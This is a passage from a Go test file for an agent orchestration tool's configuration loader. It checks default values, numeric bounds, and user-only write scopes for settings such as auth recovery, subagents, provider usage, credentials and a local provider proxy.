		if got := cfg.AuthRecovery.Delays(); !slices.Equal(got, want) {
			t.Fatalf("default delays = %v, want %v", got, want)
		}
	})
	t.Run("Should apply overrides and schedule nothing when disabled", func(t *testing.T) {
		t.Parallel()
		cfg := defaultSessionConfig()
		window, initial, maxDelay := 40*time.Second, 5*time.Second, 10*time.Second
		sessionOverlay{AuthRecovery: sessionAuthRecoveryOverlay{
			Window: &window, InitialDelay: &initial, MaxDelay: &maxDelay,
		}}.Apply(&cfg)
		want := []time.Duration{5 * time.Second, 10 * time.Second, 10 * time.Second, 10 * time.Second}
		if got := cfg.AuthRecovery.Delays(); !slices.Equal(got, want) {
			t.Fatalf("override delays = %v, want %v", got, want)
		}
		disabled := false
		sessionOverlay{AuthRecovery: sessionAuthRecoveryOverlay{Enabled: &disabled}}.Apply(&cfg)
		if got := cfg.AuthRecovery.Delays(); len(got) != 0 {
			t.Fatalf("disabled delays = %v, want none", got)
		}
	})
	t.Run("Should reject schedules that cannot fit one bounded attempt", func(t *testing.T) {
		t.Parallel()
		for _, mutate := range []func(*SessionAuthRecoveryConfig){
			func(c *SessionAuthRecoveryConfig) { c.InitialDelay = 0 },
			func(c *SessionAuthRecoveryConfig) { c.MaxDelay = c.InitialDelay - time.Second },
			func(c *SessionAuthRecoveryConfig) { c.MaxDelay = time.Hour },
			func(c *SessionAuthRecoveryConfig) { c.Window = c.InitialDelay - time.Second },
			func(c *SessionAuthRecoveryConfig) { c.Window = 2 * time.Hour },
		} {
			cfg := defaultSessionConfig()
			mutate(&cfg.AuthRecovery)
			if err := cfg.Validate(); err == nil || !strings.Contains(err.Error(), "session.auth_recovery.") {
				t.Fatalf("Validate(%#v) = %v, want auth recovery bound error", cfg.AuthRecovery, err)
			}
		}
	})
	t.Run("Should restrict auth recovery writes to global scope", func(t *testing.T) {
		t.Parallel()
		for _, path := range []string{"session.auth_recovery.enabled", "session.auth_recovery.window"} {
			parts := strings.Split(path, ".")
			if err := ValidateConfigWriteScope(WriteScopeUser, parts); err != nil {
				t.Fatal(err)
			}
			if err := ValidateConfigWriteScope(WriteScopeWorkspace, parts); err == nil ||
				!strings.Contains(err.Error(), "global-only") {
				t.Fatalf("workspace write error = %v, want global-only denial for %s", err, path)
			}
		}
	})
}

func TestSessionBusyInputConfigDefaultsAndValidation(t *testing.T) {
	t.Parallel()
	t.Run("Should default boundary waits and preserve an explicit zero overlay", func(t *testing.T) {
		t.Parallel()
		cfg := DefaultSessionBusyInputConfig()
		if cfg.SteerBoundaryTimeout != 45*time.Second {
			t.Fatalf("default boundary timeout=%s", cfg.SteerBoundaryTimeout)
		}
		zero := time.Duration(0)
		sessionBusyInputOverlay{SteerBoundaryTimeout: &zero}.Apply(&cfg)
		if cfg.Normalize().SteerBoundaryTimeout != 0 {
			t.Fatal("zero timeout was defaulted")
		}
		cfg.SteerBoundaryTimeout = -time.Second
		if err := cfg.Validate(); err == nil || !strings.Contains(err.Error(), "steer_boundary_timeout") {
			t.Fatalf("Validate()=%v", err)
		}
	})

	for _, tc := range []struct {
		name    string
		value   string
		want    string
		invalid bool
	}{
		{name: "Should default omitted mode to steer", want: "steer"},
		{name: "Should accept steer", value: "steer", want: "steer"},
		{name: "Should accept queue", value: "queue", want: "queue"},
		{name: "Should trim an explicit mode", value: " queue ", want: "queue"},
		{name: "Should preserve legacy interrupt during its compatibility window", value: "interrupt", want: "interrupt"},
		{name: "Should reject an unknown default mode", value: "automatic", invalid: true},
	} {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			cfg := SessionBusyInputConfig{DefaultMode: tc.value}
			err := cfg.Validate()
			if tc.invalid {
				if err == nil || !strings.Contains(err.Error(), "session.busy_input.default_mode") ||
					!strings.Contains(err.Error(), tc.value) {
					t.Fatalf("Validate(%q) = %v, want field and rejected value", tc.value, err)
				}
				return
			}
			if err != nil {
				t.Fatal(err)
			}
			if got := cfg.Normalize().DefaultMode; got != tc.want {
				t.Fatalf("normalized mode = %q, want %q", got, tc.want)
			}
		})
	}
}

// Invariant: a fresh home creates only retained runtime directories. Owner: config home layout (UT-001).
func TestEnsureHomeLayoutCreatesRetainedDirectories(t *testing.T) {
	t.Parallel()
	t.Run("Should create the retained home layout", func(t *testing.T) {
		t.Parallel()
		paths, err := ResolveHomePathsFrom(t.TempDir())
		if err != nil {
			t.Fatal(err)
		}
		if err := EnsureHomeLayout(paths); err != nil {
			t.Fatal(err)
		}
		for _, path := range []string{paths.AgentsDir, paths.SkillsDir, paths.ExtensionDataRoot} {
			if info, err := os.Stat(path); err != nil || !info.IsDir() {
				t.Fatalf("retained directory %q: %v", path, err)
			}
		}
		if _, err := os.Stat(
			filepath.Join(paths.HomeDir, ProfilesDirName, DefaultProfileDirName, "memory"),
		); !errors.Is(
			err,
			os.ErrNotExist,
		) {
			t.Fatalf("fresh memory directory: %v", err)
		}
	})
}

// UT-050, UT-051: merged configuration owns defaults, workspace isolation, and bounds.
func TestSubagentsConfig(t *testing.T) {
	t.Run("Should load defaults and isolate workspace overrides", func(t *testing.T) {
		t.Setenv("COMPOZY_HOME", t.TempDir())
		cfg, err := Load()
		if err != nil {
			t.Fatal(err)
		}
		if cfg.SubagentResultMaxChars() != 60000 {
			t.Fatalf("default = %d", cfg.SubagentResultMaxChars())
		}
		paths, err := ResolveHomePaths()
		if err != nil {
			t.Fatal(err)
		}
		writeFile(t, paths.ConfigFile, "[subagents]\nresult_max_chars = 70000\n")
		workspace := t.TempDir()
		writeFile(t, filepath.Join(workspace, DirName, ConfigName), "[subagents]\nresult_max_chars = 30000\n")
		local, err := Load(WithWorkspaceRoot(workspace))
		if err != nil {
			t.Fatal(err)
		}
		global, err := Load()
		if err != nil {
			t.Fatal(err)
		}
		if local.SubagentResultMaxChars() != 30000 || global.SubagentResultMaxChars() != 70000 {
			t.Fatalf("local/global = %d/%d", local.SubagentResultMaxChars(), global.SubagentResultMaxChars())
		}
		writeFile(t, filepath.Join(workspace, DirName, ConfigName), "[subagents]\nresult_max_chars = 999\n")
		_, err = Load(WithWorkspaceRoot(workspace))
		if err == nil ||
			!strings.Contains(err.Error(), "subagents.result_max_chars must be between 1000 and 1000000: 999") {
			t.Fatalf("invalid overlay = %v", err)
		}
	})
	t.Run("Should reject values outside inclusive bounds", func(t *testing.T) {
		t.Parallel()
		for _, value := range []int{0, 999, 1000001} {
			err := (SubagentsConfig{ResultMaxChars: value}).Validate()
			want := fmt.Sprintf("subagents.result_max_chars must be between 1000 and 1000000: %d", value)
			if err == nil || err.Error() != want {
				t.Fatalf("value %d: %v", value, err)
			}
		}
		for _, value := range []int{1000, 60000, 1000000} {
			if err := (SubagentsConfig{ResultMaxChars: value}).Validate(); err != nil {
				t.Fatal(err)
			}
		}
	})
}

func TestDaemonLoadConfigDefaultsAndValidation(t *testing.T) {
	t.Parallel()

	t.Run("Should expose background niceness and load admission defaults", func(t *testing.T) {
		t.Parallel()

		homePaths, err := ResolveHomePathsFrom(filepath.Join(t.TempDir(), "home"))
		if err != nil {
			t.Fatalf("ResolveHomePathsFrom() error = %v", err)
		}
		want := DaemonLoadConfig{AgentNiceness: 10, AdmissionThreshold: 1.5, AdmissionMaxWait: 2 * time.Minute}
		if got := DefaultWithHome(homePaths).Daemon.Load; got != want {
			t.Fatalf("DefaultWithHome() Daemon.Load = %#v, want %#v", got, want)
		}
	})

	testCases := []struct {
		name     string
		cfg      DaemonLoadConfig
		wantPath string
	}{
		{name: "Should allow zero to disable niceness and load admission", cfg: DaemonLoadConfig{}},
		{
			name:     "Should reject a negative niceness that would need privileges",
			cfg:      DaemonLoadConfig{AgentNiceness: -1},
			wantPath: daemonLoadAgentNicenessPath,
		},
		{
			name:     "Should reject a niceness above the Unix maximum",
			cfg:      DaemonLoadConfig{AgentNiceness: 20},
			wantPath: daemonLoadAgentNicenessPath,
		},
		{
			name:     "Should reject a negative admission threshold",
			cfg:      DaemonLoadConfig{AdmissionThreshold: -0.5, AdmissionMaxWait: time.Minute},
			wantPath: daemonLoadAdmissionThreshold,
		},
		{
			name:     "Should reject an enabled threshold without a bounded wait",
			cfg:      DaemonLoadConfig{AdmissionThreshold: 1.5},
			wantPath: daemonLoadAdmissionMaxWaitPath,
		},
		{
			name:     "Should reject a wait beyond the maximum bound",
			cfg:      DaemonLoadConfig{AdmissionThreshold: 1.5, AdmissionMaxWait: time.Hour},
			wantPath: daemonLoadAdmissionMaxWaitPath,
		},
	}
	for _, tc := range testCases {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()

			err := tc.cfg.Validate()
			if tc.wantPath == "" {
				if err != nil {
					t.Fatalf("Validate() error = %v, want nil", err)
				}
				return
			}
			if err == nil || !strings.Contains(err.Error(), tc.wantPath) {
				t.Fatalf("Validate() error = %v, want %q", err, tc.wantPath)
			}
		})
	}
}

func TestProviderUsageConfig(t *testing.T) {
	t.Parallel()
	t.Run("Should preserve provider usage defaults and explicit overrides UT-040", func(t *testing.T) {
		t.Parallel()
		cfg := DefaultWithHome(HomePaths{})
		usage := cfg.ProviderUsage
		if !usage.Enabled || usage.RefreshInterval != 5*time.Minute || len(usage.Providers) != 0 ||
			!usage.ProviderEnabled("claude") || usage.KeychainAccess("claude") {
			t.Fatalf("defaults = %#v", usage)
		}
		overlay, err := loadConfigOverlayBytes([]byte(`[provider_usage]
refresh_interval = "10m"
[provider_usage.providers.claude]
keychain_access = true
[provider_usage.providers.cursor]
enabled = false
`), "test.toml")
		if err != nil {
			t.Fatal(err)
		}
		if err := overlay.Apply(&cfg); err != nil {
			t.Fatal(err)
		}
		if err := cfg.ProviderUsage.Validate(cfg.Providers); err != nil {
			t.Fatal(err)
		}
		if !cfg.ProviderUsage.ProviderEnabled("claude") || cfg.ProviderUsage.ProviderEnabled("cursor") ||
			!cfg.ProviderUsage.KeychainAccess("claude") || cfg.ProviderUsage.RefreshInterval != 10*time.Minute {
			t.Fatalf("merged = %#v", cfg.ProviderUsage)
		}
		cfg.ProviderUsage.Enabled = false
		if cfg.ProviderUsage.ProviderEnabled("claude") {
			t.Fatal("disabled feature admits provider")
		}
	})
	for _, tc := range []struct{ name, content, want string }{
		{"Should reject short refresh interval UT-041", "[provider_usage]\nrefresh_interval = '10s'", "provider_usage.refresh_interval must be between 1m and 1h"},
		{"Should reject long refresh interval UT-041", "[provider_usage]\nrefresh_interval = '2h'", "provider_usage.refresh_interval must be between 1m and 1h"},
		{"Should reject zero refresh interval", "[provider_usage]\nrefresh_interval = '0s'", "provider_usage.refresh_interval must be between 1m and 1h"},
		{"Should reject unknown provider UT-041", "[provider_usage.providers.nonexistent]\nenabled = false", "provider_usage.providers.nonexistent"},
		{"Should reject alias provider", "[provider_usage.providers.claude-code]\nenabled = false", "provider_usage.providers.claude-code"},
		{"Should reject non Claude Keychain even when false", "[provider_usage.providers.codex]\nkeychain_access = false", "provider_usage.providers.codex.keychain_access"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			cfg := DefaultWithHome(HomePaths{})
			overlay, err := loadConfigOverlayBytes([]byte(tc.content), "test.toml")
			if err == nil {
				err = overlay.Apply(&cfg)
			}
			if err == nil {
				err = cfg.ProviderUsage.Validate(cfg.Providers)
			}
			if err == nil || !strings.Contains(err.Error(), tc.want) {
				t.Fatalf("error = %v, want %q", err, tc.want)
			}
		})
	}
	t.Run("Should accept interval boundaries and configured custom providers", func(t *testing.T) {
		t.Parallel()
		cfg := DefaultProviderUsageConfig()
		cfg.Providers = map[string]ProviderUsageProviderConfig{"custom": {Enabled: false}}
		for _, interval := range []time.Duration{time.Minute, time.Hour} {
			cfg.RefreshInterval = interval
			if err := cfg.Validate(map[string]ProviderConfig{"custom": {}}); err != nil {
				t.Fatal(err)
			}
		}
	})
	t.Run("Should reject provider usage in workspace and profile overlays UT-042", func(t *testing.T) {
		t.Parallel()
		for _, contents := range []string{"[provider_usage]", "[provider_usage]\nenabled = false", "[provider_usage.providers.claude]\nkeychain_access = true"} {
			for _, load := range []func([]byte, string) (configOverlay, error){loadWorkspaceConfigOverlayBytes, loadProfileConfigOverlayBytes} {
				if _, err := load(
					[]byte(contents),
					"overlay.toml",
				); err == nil ||
					!strings.Contains(err.Error(), "provider_usage") {
					t.Fatalf("overlay error = %v", err)
				}
			}
		}
	})
	t.Run("Should load the adapter update policy from the user config only", func(t *testing.T) {
		t.Parallel()
		cfg := DefaultWithHome(HomePaths{})
		if !cfg.ProviderAdapters.AutoUpdate {
			t.Fatal("automatic adapter updates are off by default")
		}
		for _, contents := range []string{"[provider_adapters]", "[provider_adapters]\nauto_update = false"} {
			for _, load := range []func([]byte, string) (configOverlay, error){loadWorkspaceConfigOverlayBytes, loadProfileConfigOverlayBytes} {
				if _, err := load([]byte(contents), "overlay.toml"); err == nil ||
					!strings.Contains(err.Error(), "provider_adapters") {
					t.Fatalf("overlay error = %v", err)
				}
			}
		}
		overlay, err := loadConfigOverlayBytes([]byte("[provider_adapters]\nauto_update = false"), "config.toml")
		if err != nil {
			t.Fatal(err)
		}
		if err := overlay.Apply(&cfg); err != nil || cfg.ProviderAdapters.AutoUpdate {
			t.Fatalf("applied policy = %+v, %v", cfg.ProviderAdapters, err)
		}
	})
	t.Run("Should restrict machine-wide provider writes to user scope", func(t *testing.T) {
		t.Parallel()
		for _, path := range []string{"provider_adapters.auto_update", "provider_usage.enabled", "provider_usage.refresh_interval", "provider_usage.providers.codex.enabled", "provider_usage.providers.claude.keychain_access", "remote.push.enabled", "remote.push.preview", "remote.push.notices"} {
			parts := strings.Split(path, ".")
			if err := ValidateConfigWriteScope(WriteScopeUser, parts); err != nil {
				t.Fatal(err)
			}

			if err := ValidateConfigWriteScope(WriteScopeWorkspace, parts); err == nil ||
				!strings.Contains(err.Error(), "global-only") || !strings.Contains(err.Error(), path) {
				t.Fatalf("workspace write error = %v, want global-only denial for %s", err, path)
			}
			err := ValidateConfigWriteScope(WriteScopeProfile, parts)
			validationErr, ok := errors.AsType[ValidationError](err)
			if !ok || validationErr.Code != profileConfigKeyDeniedCode || validationErr.Path != path {
				t.Fatalf("profile write error = %#v, want typed denial for %s", err, path)
			}
		}
	})
}

func TestAlwaysOnApprovalTimeout(t *testing.T) {
	t.Parallel()
	t.Run("Should default to twelve hours and validate inclusive bounds", func(t *testing.T) {
		t.Parallel()
		cfg := DefaultWithHome(HomePaths{})
		if cfg.Agents.AlwaysOn.ApprovalTimeout != 12*time.Hour {
			t.Fatal("unexpected approval timeout default")
		}
		for _, wait := range []time.Duration{time.Minute, 12 * time.Hour, 72 * time.Hour} {
			cfg.Agents.AlwaysOn.ApprovalTimeout = wait
			if err := cfg.Agents.Validate(); err != nil {
				t.Fatalf("valid wait %v: %v", wait, err)
			}
		}
		for _, wait := range []time.Duration{0, 30 * time.Second, time.Minute - time.Nanosecond, 72*time.Hour + time.Nanosecond, 73 * time.Hour} {
			cfg.Agents.AlwaysOn.ApprovalTimeout = wait
			if err := cfg.Agents.Validate(); err == nil {
				t.Fatalf("accepted invalid wait %v", wait)
			}
		}
	})
}

func TestAlwaysOnTriageConfiguration(t *testing.T) {
	t.Run("Should bound each move setting and keep the other setting", func(t *testing.T) {
		t.Parallel()
		cfg := DefaultWithHome(HomePaths{})
		move := &cfg.Agents.AlwaysOn.Move
		if move.MaxPayloadBytes != 16<<20 || move.PhaseTimeout != 10*time.Minute {
			t.Fatalf("move defaults = %+v", move)
		}
		for _, limit := range []int64{0, 1<<20 - 1, 1 << 20, 256 << 20, 256<<20 + 1} {
			AlwaysOnOverlay{Move: AlwaysOnMoveOverlay{MaxPayloadBytes: &limit}}.Apply(&cfg.Agents.AlwaysOn)
			err := cfg.Agents.Validate()
			if move.PhaseTimeout != 10*time.Minute || (err == nil) != (limit >= 1<<20 && limit <= 256<<20) {
				t.Fatalf("move size %d: %+v, %v", limit, move, err)
			}
		}
		move.MaxPayloadBytes = 32 << 20
		for _, wait := range []time.Duration{0, time.Minute - 1, time.Minute, 15 * time.Minute, 15*time.Minute + 1} {
			AlwaysOnOverlay{Move: AlwaysOnMoveOverlay{PhaseTimeout: &wait}}.Apply(&cfg.Agents.AlwaysOn)
			err := cfg.Agents.Validate()
			if move.MaxPayloadBytes != 32<<20 || (err == nil) != (wait >= time.Minute && wait <= 15*time.Minute) {
				t.Fatalf("move timeout %v: %+v, %v", wait, move, err)
			}
		}
	})
	t.Run("Should permit one to sixteen live members and preserve an explicit disable", func(t *testing.T) {
		t.Parallel()
		cfg := DefaultWithHome(HomePaths{})
		if got := cfg.Agents.AlwaysOn.Swarm; !got.Enabled || got.MaxLiveMembers != 4 {
			t.Fatalf("default team: %+v", got)
		}
		for _, limit := range []int{0, 1, 16, 17} {
			AlwaysOnOverlay{
				Swarm: AlwaysOnSwarmOverlay{Enabled: new(false), MaxLiveMembers: &limit},
			}.Apply(
				&cfg.Agents.AlwaysOn,
			)
			err := cfg.Agents.Validate()
			if cfg.Agents.AlwaysOn.Swarm.Enabled || (err == nil) != (limit >= 1 && limit <= 16) {
				t.Fatalf("limit %d: %v", limit, err)
			}
		}
	})
	t.Run("Should default the unattended brake and preserve an explicit disabled overlay", func(t *testing.T) {
		t.Parallel()
		cfg := DefaultWithHome(HomePaths{})
		if cfg.Agents.AlwaysOn.UnattendedTurnLimit != 300 {
			t.Fatalf("default limit=%d", cfg.Agents.AlwaysOn.UnattendedTurnLimit)
		}
		for _, limit := range []int64{0, 12, 300} {
			AlwaysOnOverlay{UnattendedTurnLimit: &limit}.Apply(&cfg.Agents.AlwaysOn)
			if cfg.Agents.AlwaysOn.UnattendedTurnLimit != limit {
				t.Fatalf("overlay limit=%d want=%d", cfg.Agents.AlwaysOn.UnattendedTurnLimit, limit)
			}
			if err := cfg.Agents.Validate(); err != nil {
				t.Fatal(err)
			}
		}
		cfg.Agents.AlwaysOn.UnattendedTurnLimit = -1
		if cfg.Agents.Validate() == nil {
			t.Fatal("negative unattended limit accepted")
		}
	})

	t.Run("Should default to two proposals and accept every documented proposal limit", func(t *testing.T) {
		t.Parallel()
		cfg := DefaultWithHome(HomePaths{})
		if cfg.Agents.AlwaysOn.MaxProposals != 2 {
			t.Fatalf("default proposals = %d", cfg.Agents.AlwaysOn.MaxProposals)
		}
		for limit := 1; limit <= 20; limit++ {
			cfg.Agents.AlwaysOn.MaxProposals = limit
			if err := cfg.Agents.Validate(); err != nil {
				t.Fatalf("limit %d: %v", limit, err)
			}
		}
	})

	t.Run("Should reject unsafe triage limits while accepting defaults", func(t *testing.T) {
		t.Parallel()
		cfg := DefaultWithHome(HomePaths{})
		if cfg.Agents.AlwaysOn.TriageTimeout != 10*time.Minute {
			t.Fatalf("triage timeout=%v", cfg.Agents.AlwaysOn.TriageTimeout)
		}
		if err := cfg.Agents.Validate(); err != nil {
			t.Fatal(err)
		}
		for _, mutate := range []func(*AlwaysOnConfig){
			func(c *AlwaysOnConfig) { c.RotationThreshold = 0 },
			func(c *AlwaysOnConfig) { c.RotationThreshold = 1.1 },
			func(c *AlwaysOnConfig) { c.MaxProposals = 21 },
			func(c *AlwaysOnConfig) { c.TriageTimeout = 0 },
		} {
			candidate := cfg.Agents
			mutate(&candidate.AlwaysOn)
			if candidate.Validate() == nil {
				t.Fatalf("invalid limits accepted: %+v", candidate.AlwaysOn)
			}
		}
	})
}

func TestPermissionLevelOrdering(t *testing.T) {
	t.Parallel()
	t.Run("Should validate and strictly order all five levels", func(t *testing.T) {
		t.Parallel()
		modes := []PermissionMode{PermissionModeDenyAll, PermissionModeApproveReads,
			PermissionModeApproveEdits, PermissionModeAuto, PermissionModeApproveAll}
		for i, mode := range modes {
			if err := mode.Validate("permissions.mode"); err != nil {
				t.Fatal(err)
			}
			if mode.Rank() != i {
				t.Fatalf("rank(%s)=%d, want %d", mode, mode.Rank(), i)
			}
		}
	})
}

func TestHeartbeatSourceConfig(t *testing.T) {
	for _, scope := range []string{RoleFieldSourceWorkspace, RoleFieldSourceProfile} {
		t.Run("Should ignore source overlays in "+scope+" [UT-062]", func(t *testing.T) {
			t.Parallel()
			cfg := Config{Agents: AgentsConfig{Heartbeat: DefaultHeartbeatConfig()}}
			overlay, err := loadConfigOverlayBytes(
				[]byte("[agents.heartbeat.sources]\nmax_items=99\nscripts_enabled=false\n"),
				"overlay",
			)
			if err != nil {
				t.Fatal(err)
			}
			if err := applyConfigOverlay(&cfg, &overlay, scope); err != nil {
				t.Fatal(err)
			}
			if cfg.Agents.Heartbeat.Sources.MaxItems != 20 || !cfg.Agents.Heartbeat.Sources.ScriptsEnabled {
				t.Fatalf("config=%+v", cfg.Agents.Heartbeat.Sources)
			}
		})
	}
	t.Run("Should reject reserved runtime environment names", func(t *testing.T) {
		t.Parallel()
		cfg := DefaultHeartbeatSourcesConfig()
		cfg.EnvAllow = []string{"COMPOZY_SESSION_ID"}
		if err := cfg.Validate(); err == nil {
			t.Fatal("accepted runtime identity variable")
		}
	})
	t.Run("Should reject out of bounds source limits", func(t *testing.T) {
		t.Parallel()
		if err := (HeartbeatSourcesConfig{}).Validate(); err == nil {
			t.Fatal("accepted all zero source limits")
		}
		cfg := DefaultHeartbeatSourcesConfig()
		cfg.MaxItems = 101
		if err := cfg.Validate(); err == nil {
			t.Fatal("accepted 101 items")
		}
		cfg = DefaultHeartbeatSourcesConfig()
		cfg.Timeout = 0
		cfg.MaxPerAgent = 0
		if err := cfg.Validate(); err == nil {
			t.Fatal("accepted invalid zero limits")
		}
	})
}

func TestCheckInToolConfiguration(t *testing.T) {
	t.Run("Should validate the check-in tool bounds [UT-031]", func(t *testing.T) {
		t.Parallel()
		cfg := DefaultWithHome(HomePaths{})
		if cfg.Agents.AlwaysOn.AutoAcceptPerDay != 20 || cfg.Agents.AlwaysOn.CheckInTools != "enabled" ||
			cfg.Agents.AlwaysOn.CheckInMaxToolCalls != 25 ||
			cfg.Agents.AlwaysOn.CheckInMaxWriteCalls != 5 ||
			cfg.Agents.AlwaysOn.CheckInAuditRetention != 720*time.Hour {
			t.Fatalf("defaults=%+v", cfg.Agents.AlwaysOn)
		}
		for _, mutate := range []func(*AlwaysOnConfig){func(c *AlwaysOnConfig) { c.AutoAcceptPerDay = -1 }, func(c *AlwaysOnConfig) { c.AutoAcceptPerDay = 201 }, func(c *AlwaysOnConfig) { c.CheckInTools = "other" }, func(c *AlwaysOnConfig) { c.CheckInMaxToolCalls = 0 }, func(c *AlwaysOnConfig) { c.CheckInMaxToolCalls = 101 }, func(c *AlwaysOnConfig) { c.CheckInMaxWriteCalls = 51 }, func(c *AlwaysOnConfig) { c.CheckInAuditRetention = time.Hour }} {
			candidate := cfg
			mutate(&candidate.Agents.AlwaysOn)
			if err := candidate.Agents.Validate(); err == nil {
				t.Fatalf("invalid configuration accepted: %+v", candidate.Agents.AlwaysOn)
			}
		}
	})
}

func TestAutoCompactWindow(t *testing.T) {
	t.Parallel()
	t.Run("Should overlay the provider window without losing it to unrelated edits", func(t *testing.T) {
		t.Parallel()
		home, err := ResolveHomePathsFrom(t.TempDir())
		if err != nil {
			t.Fatal(err)
		}
		workspace := t.TempDir()
		writeFile(t, home.ConfigFile, "[providers.claude]\nauto_compact_window = 400000\n")
		path := filepath.Join(workspace, DirName, ConfigName)
		for _, step := range []struct {
			contents string
			want     int
		}{
			{"[providers.claude]\ndisplay_name = \"Claude\"\n", 400000},
			{"[providers.claude]\nauto_compact_window = 200000\n", 200000},
		} {
			writeFile(t, path, step.contents)
			cfg, err := LoadForHome(home, WithWorkspaceRoot(workspace), withoutDotEnv())
			if err != nil {
				t.Fatal(err)
			}
			if got := cfg.Providers["claude"].AutoCompactWindow; got == nil || *got != step.want {
				t.Fatalf("window = %v, want %d", got, step.want)
			}
		}
	})
	for _, tc := range []struct {
		name, value, wantErr string
	}{
		{"Should accept the minimum", "100000", ""},
		{"Should accept the maximum", "1000000", ""},
		{"Should reject zero", "0", "auto_compact_window"},
		{"Should reject a negative window", "-1", "auto_compact_window"},
		{"Should reject below minimum", "99999", "auto_compact_window"},
		{"Should reject above maximum", "1000001", "auto_compact_window"},
		{"Should reject malformed input", "\"200k\"", "toml:"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			home, err := ResolveHomePathsFrom(t.TempDir())
			if err != nil {
				t.Fatal(err)
			}
			if err := os.WriteFile(
				home.ConfigFile,
				[]byte("[providers.claude]\nauto_compact_window = "+tc.value+"\n"),
				0600,
			); err != nil {
				t.Fatal(err)
			}
			cfg, err := LoadForHome(home, withoutDotEnv())
			if tc.wantErr != "" {
				if err == nil || !strings.Contains(err.Error(), tc.wantErr) {
					t.Fatalf("window error = %v, want %q", err, tc.wantErr)
				}
				return
			}
			if err != nil {
				t.Fatal(err)
			}
			agent, err := ParseAgentDef(
				[]byte("---\nname: compact-worker\nprovider: claude\nauto_compact_window: 200000\n---\nWork.\n"),
			)
			if err != nil {
				t.Fatal(err)
			}
			resolved, err := cfg.ResolveAgent(agent)
			if err != nil {
				t.Fatal(err)
			}
			if resolved.AutoCompactWindow == nil || *resolved.AutoCompactWindow != 200000 {
				t.Fatalf("agent window = %v", resolved.AutoCompactWindow)
			}
			agent.AutoCompactWindow = nil
			resolved, err = cfg.ResolveAgent(agent)
			if err != nil {
				t.Fatal(err)
			}
			if resolved.AutoCompactWindow == nil ||
				*resolved.AutoCompactWindow != *cfg.Providers["claude"].AutoCompactWindow {
				t.Fatal("provider window was not inherited")
			}
		})
	}
}

func TestAgentLeanEnvironment(t *testing.T) {
	t.Parallel()
	for _, value := range []string{"true", "false"} {
		t.Run("Should preserve authored lean environment "+value, func(t *testing.T) {
			t.Parallel()
			agent, err := ParseAgentDef(
				[]byte("---\nname: lean-worker\nprovider: claude\nlean_environment: " + value + "\n---\nWork.\n"),
			)
			if err != nil {
				t.Fatal(err)
			}
			cloned := CloneAgentDef(agent)
			cfg := DefaultWithHome(HomePaths{})
			resolved, err := cfg.ResolveAgent(cloned)
			if err != nil {
				t.Fatal(err)
			}
			got := resolved.LeanEnvironmentValue()
			if got == nil || *got != (value == "true") {
				t.Fatalf("lean environment=%v", got)
			}
			*agent.LeanEnvironment = !*agent.LeanEnvironment
			if *cloned.LeanEnvironment != *got {
				t.Fatal("clone aliases authored setting")
			}
		})
	}
}

func TestCredentialsConfig(t *testing.T) {
	t.Parallel()
	t.Run("Should bound request and grant durations in user config (UT-005)", func(t *testing.T) {
		t.Parallel()
		for _, tc := range []struct {
			ttl, maxGrant string
			valid         bool
		}{{"10m", "0", true}, {"72h", "24h", true}, {"9m", "0", false}, {"73h", "8h", false}, {"24h", "-1m", false}, {"24h", "25h", false}, {"bad", "0", false}, {"24h", "bad", false}} {
			if err := (CredentialsConfig{RequestTTL: tc.ttl, MaxGrant: tc.maxGrant}).validate(); (err == nil) != tc.valid {
				t.Errorf("unexpected result for %v", tc)
			}
		}
	})
	t.Run("Should refuse project and profile overrides (UT-005)", func(t *testing.T) {
		t.Parallel()
		data := []byte("[credentials]\nmax_grant = '1h'\n")
		if _, err := loadWorkspaceConfigOverlayBytes(data, "project"); err == nil {
			t.Error("project accepted")
		}
		if _, err := loadProfileConfigOverlayBytes(data, "profile"); err == nil {
			t.Error("profile accepted")
		}
	})
}

func TestProviderProxyConfig(t *testing.T) {
	t.Parallel()
	source := []byte(`[provider_proxy]
enabled = true
base_url = "http://127.0.0.1:8317"
client_key_ref = "vault:providers/provider-proxy/client-key"
management_key_ref = "env:PROXY_MANAGEMENT"
[provider_proxy.providers]
claude = "automatic"
agy = "automatic"
codex = "direct"
`)
	t.Run("Should reject provider_proxy in workspace config", func(t *testing.T) {
		_, err := loadWorkspaceConfigOverlayBytes(source, "test.toml")
		if err == nil || !strings.Contains(err.Error(), "provider_proxy requires user scope") {
			t.Fatalf("loadWorkspaceConfigOverlayBytes() error = %v, want user-scope denial", err)
		}
	})
	t.Run("Should reject provider_proxy in profile config", func(t *testing.T) {
		_, err := loadProfileConfigOverlayBytes(source, "test.toml")
		validationErr, ok := errors.AsType[ValidationError](err)
		if !ok || validationErr.Code != profileConfigKeyDeniedCode || validationErr.Path != "provider_proxy" {
			t.Fatalf("loadProfileConfigOverlayBytes() error = %#v, want profile denial for provider_proxy", err)
		}
	})
	for _, key := range []string{
		"enabled",
		"kind",
		"client_key_ref",
		"management_key_ref",
		"base_url",
		"providers.claude",
		"providers.codex",
		"providers.agy",
		"recheck_accounts",
		"resume_sessions",
	} {
		t.Run("Should deny tool config mutation for "+key, func(t *testing.T) {
			for _, classify := range []func([]string) (PathPolicy, error){
				ClassifyToolConfigPath,
				ClassifyToolConfigUnsetPath,
			} {
				p, err := classify(strings.Split("provider_proxy."+key, "."))
				if err != nil || p.Denial == ConfigPathAllowed {
					t.Fatalf("path %q allowed or errored: policy=%+v err=%v", key, p, err)
				}
			}
		})
	}
	overlay, err := loadConfigOverlayBytes(source, "test.toml")
	if err != nil {
		t.Fatal(err)
	}
	homePaths, err := ResolveHomePathsFrom(filepath.Join(t.TempDir(), "home"))
	if err != nil {
		t.Fatal(err)
	}
	cfg := DefaultWithHome(homePaths)
	if err = overlay.Apply(&cfg); err != nil {
		t.Fatal(err)
	}
	p := cfg.ProviderProxy
	t.Run("Should apply defaults and validate user-scope provider proxy config", func(t *testing.T) {
		if err := p.Validate(); err != nil || !p.ResumeSessions || !p.RecheckAccounts || p.Kind != "cliproxyapi" ||
			p.Providers["codex"] != "direct" {
			t.Fatalf("invalid defaults: %v", err)
		}
	})
	for _, field := range []string{
		"kind",
		"base_url",
		"client_key_ref",
		"management_key_ref",
		"providers.unknown",
		"providers.pi",
		"providers.codex",
	} {
		t.Run("Should reject invalid "+field, func(t *testing.T) {
			q := p
			switch field {
			case "kind":
				q.Kind = "unknown"
			case "base_url":
				q.BaseURL = ""
			case "client_key_ref":
				q.ClientKeyRef = "plain"
